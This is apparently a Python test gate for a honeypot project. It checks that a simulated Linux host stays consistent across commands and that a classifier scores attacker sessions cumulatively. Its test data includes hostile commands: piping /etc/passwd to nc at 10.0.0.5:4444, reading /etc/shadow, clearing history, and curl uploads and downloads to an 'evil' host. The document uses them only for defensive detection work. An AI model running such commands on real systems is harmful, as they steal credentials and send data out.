#!/usr/bin/env python3
"""Task 4.17 gate — the four tells a live AI attacker found, and a session-level judgement.

What this gate exists to catch:

1. **Cross-command contradictions coming back.** Every defect in this task has the same
   shape: two parts of the fabricated host disagreeing with each other. `crontab` missing
   while cron ran; `/root` listing `.ssh` while `.ssh` denied existing; `find -type f`
   returning directories; `cat` reading a file `rm` denied. No single-command probe can see
   any of them, so the gate drives the multi-command sequences directly.
2. **The probe suite going blind again.** Four new probes were added, so the gate asserts
   they fire on the PRE-fix behaviour. A suite that reports clean immediately after you fix
   everything it tests is evidence of blindness, not of stealth.
3. **A read being scored as a write.** `crontab -l` is reconnaissance and `crontab -e` is
   persistence. The first pattern written matched `crontab \\S+`, which swallowed `-l` and
   labelled every listing as a persistence write.
4. **A posture that relaxes.** The whole point of the disposition is that it is cumulative:
   thirty `ls` commands after a credential read must not dilute it. This is the opposite
   property to the tactic posterior, and it is the property most likely to be broken by a
   future "improvement".
5. **Confidence falling as the label hardens.** The operator sees the posture escalate and
   the number back off, which reads as a bug. Confidence is monotone by construction.
"""

from __future__ import annotations

import ast
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from gnsr.eval.detectability import (  # noqa: E402
    PROBES,
    SEVERITY_WEIGHT,
    _crontab_denied_while_cron_is_scheduled,
    _find_type_f_returned_directories,
    _listed_entry_then_denied,
    _readable_but_not_removable,
    run_probes,
)
from gnsr.honeypot.disposition import (  # noqa: E402
    INDICATOR_SEVERITY,
    POSTURES,
    SessionDisposition,
    indicators_for,
)
from gnsr.honeypot.live_session import LiveSessionEngine, VirtualHost  # noqa: E402

SOURCE = ROOT / "src" / "gnsr" / "honeypot" / "live_session.py"
DISPOSITION = ROOT / "src" / "gnsr" / "honeypot" / "disposition.py"
DASHBOARD = ROOT / "src" / "gnsr" / "honeypot" / "dashboard.html"
REPORT = ROOT / "reports" / "task_4_17_cross_command_and_posture.md"
PROCESSED = ROOT / "data" / "processed"
DECEPTION_JSON = PROCESSED / "deception.json"

NEW_PROBES = {
    "crontab_denied_but_scheduled",
    "ssh_dir_listed_then_denied",
    "find_perm_returns_directories",
    "readable_but_not_removable",
}

ATTACK_CHAIN = [
    "whoami", "ls -la /root", "ps aux", "cat /etc/passwd",
    "find / -perm -4000 -type f", "cat /etc/shadow", "crontab -e",
    'bash -c "cat /etc/passwd | nc 10.0.0.5 4444"', "history -c",
]
BENIGN_ADMIN = [
    "uptime", "df -h", "systemctl status nginx", "tail -20 /var/log/syslog",
    "ls /var/www", "journalctl -u nginx -n 50",
]

checks: list[tuple[bool, str, str]] = []


def add(ok: object, label: str, detail: str = "") -> None:
    checks.append((bool(ok), label, detail))


def _emit(rows: list[tuple[bool, str, str]]) -> int:
    passed = sum(1 for ok, _, _ in rows if ok)
    for ok, label, detail in rows:
        print(f"  [{'PASS' if ok else 'FAIL'}] {label}" + (f" — {detail}" if detail else ""))
    print(f"\n{passed}/{len(rows)} checks passed")
    return 0 if passed == len(rows) else 1


def _disposition(commands: list[str]) -> SessionDisposition:
    tracker = SessionDisposition()
    for command in commands:
        tracker.observe(command)
    return tracker


def main() -> int:
    host = VirtualHost()

    # --- defect 1: crontab exists and agrees with the schedule ---------------
    listing = host.run("crontab -l")
    add("command not found" not in listing, "`crontab -l` is served, not 'command not found'")
    add("run-parts" in listing, "`crontab -l` returns the schedule")
    add(host.run("cat /var/spool/cron/crontabs/root").strip() == listing.strip(),
        "the spool file and `crontab -l` agree")
    add("cron" in host.run("ps aux"), "the process table still shows cron running")
    add("crontab -l" not in host.run("cat /etc/crontab"),
        "the system crontab and the user crontab are different files")
    add(host.run("crontab -r") == "" and host.run("crontab -l") == "no crontab for root",
        "`crontab -r` removes silently and `-l` then reports no crontab")

    # --- defect 2: /root/.ssh is listed AND readable ------------------------
    host = VirtualHost()
    # `ls -A`, because plain `ls` hides dotfiles on every real system — `.ssh` is only
    # listed by a command that asks for hidden entries. The check is the same: /root/.ssh
    # is listed AND readable.
    add(".ssh" in host.run("ls -A /root").split(), "`ls -A /root` lists .ssh")
    ssh_listing = host.run("ls -la /root/.ssh")
    add("No such file" not in ssh_listing and "cannot access" not in ssh_listing,
        "`ls -la /root/.ssh` succeeds")
    add(all(name in ssh_listing for name in ("authorized_keys", "id_ed25519", "known_hosts")),
        "the key directory has plausible contents")
    add("ssh-ed25519" in host.run("cat /root/.ssh/authorized_keys"),
        "`authorized_keys` is readable and well-formed")

    # --- defect 3: find honours -type and -perm -----------------------------
    host = VirtualHost()
    setuid = {ln.strip() for ln in host.run("find / -perm -4000 -type f").splitlines() if ln.strip()}
    add(bool(setuid), "`find -perm -4000 -type f` returns something")
    add(not (setuid & {"/", "/etc", "/usr", "/proc", "/dev", "/var", "/root"}),
        "the setuid sweep returns FILES, not directories")
    add("/usr/bin/sudo" in setuid and "/usr/bin/passwd" in setuid,
        "the setuid set contains the real Ubuntu binaries")
    add(host.run("find /etc -type f -name passwd").splitlines() == ["/etc/passwd"],
        "`find -type f -name` filters correctly")
    add("/etc" in host.run("find / -type d -name etc").splitlines(),
        "`find -type d` returns directories")

    # --- defect 4: a readable file is removable -----------------------------
    host = VirtualHost()
    add("No such file" not in host.run("cat /root/.bash_history"),
        "`cat /root/.bash_history` reads it")
    add(host.run("rm /root/.bash_history") == "", "`rm` of the same file succeeds")
    add("No such file" in host.run("cat /root/.bash_history"),
        "the removal is visible to the next read")
    add(".bash_history" not in host.run("ls /root").split(),
        "the removal is visible to the next listing")
    add("Is a directory" in host.run("rm /root/.ssh"),
        "`rm` without -r refuses a directory")
    add(host.run("rm -rf /root/.ssh") == "" and ".ssh" not in host.run("ls /root").split(),
        "`rm -rf` removes a directory tree")

    # --- the tombstone is reversible ----------------------------------------
    host = VirtualHost()
    host.run("rm /etc/hostname")
    removed = "No such file" in host.run("cat /etc/hostname")
    host.run("touch /etc/hostname")
    add(removed and "No such file" not in host.run("cat /etc/hostname"),
        "`rm f` then `touch f` restores the file")

    # --- consistency: ls -l, stat and wc agree about one path ---------------
    host = VirtualHost()
    line = host.run("ls -l /usr/bin/sudo")
    size = line.split()[4] if len(line.split()) > 4 else ""
    add(line.startswith("-rwsr-xr-x"), "a setuid binary shows its mode in `ls -l`", line[:12])
    add(f"Size: {size}" in host.run("stat /usr/bin/sudo"),
        "`stat` agrees with `ls -l` about the size")
    add(size in host.run("wc -c /usr/bin/sudo"), "`wc -c` agrees with `ls -l` about the size")

    # --- curl localhost cannot fail DNS -------------------------------------
    host = VirtualHost()
    add("Welcome to nginx" in host.run("curl http://localhost/"),
        "`curl localhost` reaches the local nginx the socket table advertises")
    add("Could not resolve" not in host.run("curl http://10.0.9.9/x"),
        "an IP literal does not fail name resolution")

    # --- the probe suite grew and did not go blind --------------------------
    names = {probe.name for probe in PROBES}
    add(NEW_PROBES <= names, "the four cross-command probes are in the suite",
        str(sorted(NEW_PROBES - names)) or "all present")
    report = run_probes(VirtualHost().run, name="VirtualHost (Task 4.17)")
    add(report.errors == [], "no probe errors", str(report.errors))
    add(len(report.tells) == 0, "the fixed surface fires on NO probe",
        f"{len(report.tells)} tells of {report.probes}")
    add(report.fingerprinting_resistance == 1.0, "fingerprinting resistance is 1.000")

    # controls: each new predicate must fire on the PRE-fix behaviour
    add(_crontab_denied_while_cron_is_scheduled(
        "bash: crontab: command not found\nSHELL=/bin/sh\nrun-parts --report /etc/cron.hourly"),
        "control: the crontab probe fires on the old behaviour")
    add(_listed_entry_then_denied(
        ".bashrc  .ssh\n---\nls: cannot access '/root/.ssh': No such file or directory"),
        "control: the .ssh probe fires on the old behaviour")
    add(_find_type_f_returned_directories("/\n/bin\n/etc\n/usr/bin/passwd"),
        "control: the find probe fires on the old behaviour")
    add(_readable_but_not_removable(
        "whoami\n---\nrm: cannot remove '/root/.bash_history': No such file or directory\n---\n"
        "whoami"),
        "control: the rm probe fires on the old behaviour")
    # and must NOT fire when the responder simply lacks the command
    add(not _find_type_f_returned_directories("bash: find: command not found"),
        "the find probe does not fire on a responder without find")
    add(not _readable_but_not_removable("cat: /x: No such file or directory\n---\n---\n"
                                        "cat: /x: No such file or directory"),
        "the rm probe does not fire on a file that never existed")
    add(not _crontab_denied_while_cron_is_scheduled("crontab: command not found"),
        "the crontab probe needs BOTH halves of the contradiction")

    # --- the disposition: reads are not writes ------------------------------
    add(indicators_for("crontab -l") == ["service_probe"],
        "`crontab -l` is reconnaissance, not persistence", str(indicators_for("crontab -l")))
    add(indicators_for("crontab -e") == ["persistence"],
        "`crontab -e` is persistence", str(indicators_for("crontab -e")))
    add(indicators_for("systemctl status nginx") == ["service_probe"],
        "`systemctl status` is a read")
    add(indicators_for("systemctl enable x") == ["persistence"],
        "`systemctl enable` is a write")
    add(indicators_for("sudo -l") == ["privilege_recon"],
        "`sudo -l` is reconnaissance OF privilege")
    add(indicators_for("su -") == ["privilege_escalation"],
        "`su -` is an escalation attempt")
    add(INDICATOR_SEVERITY["privilege_recon"] < INDICATOR_SEVERITY["privilege_escalation"],
        "privilege reconnaissance outranks neither escalation nor recon")
    for command in ("ps aux", "df -h", "cat /etc/passwd", "ls -la", "whoami", "uname -a"):
        add(indicators_for(command) == ["recon"],
            f"`{command}` is reconnaissance, not execution", str(indicators_for(command)))
    add(indicators_for("curl http://localhost/") == ["service_probe"],
        "`curl localhost` is a local service probe, not a download")
    add(indicators_for("curl -T /tmp/a http://evil/x") == ["exfiltration"],
        "`curl -T` is exfiltration, not a download")
    add(indicators_for("curl -O http://evil/x.sh") == ["download"],
        "`curl -O` is a download")
    add(indicators_for("unset HISTFILE") == ["anti_forensics"],
        "the uppercase HISTFILE flag is matched (the patterns are case-insensitive)")

    # --- the disposition: the posture behaves like an analyst --------------
    benign = _disposition(BENIGN_ADMIN).estimate()
    add(benign.posture == "benign", "a read-only admin session is benign",
        f"{benign.posture} malice={benign.malice}")
    add(benign.malice < 0.2, "and its malice score stays low", str(benign.malice))

    recon = _disposition(["ls /", "whoami", "cat /etc/passwd", "sudo -l",
                          "find / -perm -4000 -type f"]).estimate()
    add(recon.posture == "suspicious", "reconnaissance plus a setuid sweep is suspicious",
        recon.posture)

    attack = _disposition(ATTACK_CHAIN).estimate()
    add(attack.posture == "malicious", "the full chain is malicious", attack.posture)
    add(attack.severity == 5, "the chain reaches the top severity")
    add(attack.primary == "anti_forensics", "the worst indicator leads", str(attack.primary))
    add(attack.summary().startswith("MALICIOUS"), "the summary names the posture",
        attack.summary())

    # the defining property: cumulative, and it never relaxes
    tracker = _disposition(["cat /etc/shadow"])
    add(tracker.estimate().posture == "malicious", "one credential read is already malicious")
    for _ in range(30):
        relaxed = tracker.observe("ls -la")
    add(relaxed.posture == "malicious",
        "30 benign commands afterwards do NOT relax it", relaxed.posture)
    add(relaxed.malice > 0.9, "and the malice score does not fall", str(relaxed.malice))
    add(_disposition(["ls -la"] * 40 + ["cat /etc/shadow"]).estimate().posture == "malicious",
        "volume cannot drown a single severe act")

    # progression and monotone confidence
    tracker = SessionDisposition()
    postures, confidences = [], []
    for command in ATTACK_CHAIN:
        estimate = tracker.observe(command)
        postures.append(estimate.posture)
        confidences.append(estimate.confidence)
    add(postures == sorted(postures, key=POSTURES.index),
        "the posture never goes backwards", str(postures))
    add(confidences == sorted(confidences),
        "confidence never falls, including across a band change", str(confidences))
    add(postures[0] == "benign" and postures[-1] == "malicious",
        "the chain starts benign and ends malicious")
    add(SessionDisposition().estimate().confidence == 0.0,
        "an empty session has zero confidence")

    # determinism
    add(_disposition(ATTACK_CHAIN).estimate().as_dict()
        == _disposition(ATTACK_CHAIN).estimate().as_dict(),
        "the estimate is deterministic")

    # --- the engine carries it through --------------------------------------
    engine = LiveSessionEngine.from_artifacts(PROCESSED, semantic=False)
    turn = None
    for command in ATTACK_CHAIN:
        turn = engine.process(command)
    add(turn is not None and turn.posture == "malicious",
        "the live engine reports the posture on the turn", getattr(turn, "posture", None))
    payload = turn.as_dict()
    for field in ("posture", "posture_confidence", "malice", "disposition_summary",
                  "disposition_reasons", "indicators"):
        add(field in payload, f"LiveTurn serialises `{field}`")
    add(isinstance(payload["indicators"], list) and payload["indicators"],
        "the indicator breakdown travels with the turn")

    # the tactic and the posture are DIFFERENT claims and may disagree
    engine = LiveSessionEngine.from_artifacts(PROCESSED, semantic=False)
    disagreements = 0
    for command in ATTACK_CHAIN:
        result = engine.process(command)
        if result.posture != "benign" and result.tactic not in {"credential-access",
                                                               "persistence", "impact",
                                                               "privilege-escalation",
                                                               "exfiltration",
                                                               "defense-evasion"}:
            disagreements += 1
    add(disagreements > 0,
        "the per-command tactic disagrees with the posture — which is WHY the posture exists",
        f"{disagreements} commands where the tactic did not name the hostile act")

    # --- the transport is opt-in and the dashboard shows it ------------------
    ssh_source = (ROOT / "src" / "gnsr" / "honeypot" / "ssh_server.py").read_text(
        encoding="utf-8")
    tree = ast.parse(ssh_source)
    defaults: dict[str, ast.expr] = {}
    for node in ast.walk(tree):
        # BOTH kinds: these handlers are `async def`, and an earlier version of this check
        # matched only `ast.FunctionDef`, found nothing, and reported a false failure.
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node.name in {
                "_interactive_process", "start_server_async"}:
            positional = node.args.args[-len(node.args.defaults):] if node.args.defaults else []
            for arg, default in zip(positional, node.args.defaults):
                defaults[arg.arg] = default
            for arg, default in zip(node.args.kwonlyargs, node.args.kw_defaults):
                if default is not None:
                    defaults[arg.arg] = default
    add("operator_telemetry" in defaults, "the telemetry flag exists on both entry points",
        str(sorted(defaults)))
    add(isinstance(defaults.get("operator_telemetry"), ast.Constant)
        and defaults["operator_telemetry"].value is False,
        "operator telemetry is still OFF by default after the posture line was added")
    add('"posture": turn.posture' in ssh_source,
        "the dashboard payload carries the posture")

    html = DASHBOARD.read_text(encoding="utf-8") if DASHBOARD.exists() else ""
    add('id="postureValue"' in html, "the dashboard has a posture card")
    add("SESSION POSTURE" in html, "the posture card is labelled")
    add("PER-COMMAND TACTIC" in html,
        "the tactic card is relabelled so the two claims are not confused")
    add("renderPosture" in html and "maliceFill" in html,
        "the dashboard renders the posture and the malice gauge")
    add("posture" in html and "disposition_summary" in html,
        "the dashboard reads the posture fields from the event payload")

    # --- the committed artifact is current ----------------------------------
    if DECEPTION_JSON.exists():
        payload = json.loads(DECEPTION_JSON.read_text(encoding="utf-8"))
        responders = payload["detectability"]["responders"]
        add(all(r["tells"] == 0 for r in responders),
            "the committed deception artifact shows both responders clean",
            str([r["tells"] for r in responders]))
        add(payload["probe_count"] == len(PROBES),
            "the committed artifact was regenerated with the new probe count",
            f"{payload['probe_count']} vs {len(PROBES)}")
    else:
        add(False, "the deception artifact exists", str(DECEPTION_JSON))

    # --- the report states the findings --------------------------------------
    text = REPORT.read_text(encoding="utf-8").lower() if REPORT.exists() else ""
    add(bool(text), "the task report exists")
    for phrase in ("crontab", ".ssh", "setuid", "removable", "cross-command", "posture",
                   "malicious", "benign", "reads are not writes", "never relax"):
        add(phrase in text, f"report states: {phrase}")

    # --- the module documents why it is not recency-weighted -----------------
    doc = DISPOSITION.read_text(encoding="utf-8")
    add("not recency-weighted" in doc or "NOT recency-weighted" in doc,
        "the disposition module documents why it does not decay")
    add("cumulative" in doc.lower(), "and that it is cumulative")
    add(SEVERITY_WEIGHT["critical"] > SEVERITY_WEIGHT["low"],
        "the severity weighting is unchanged")

    return _emit(checks)


if __name__ == "__main__":
    sys.exit(main())
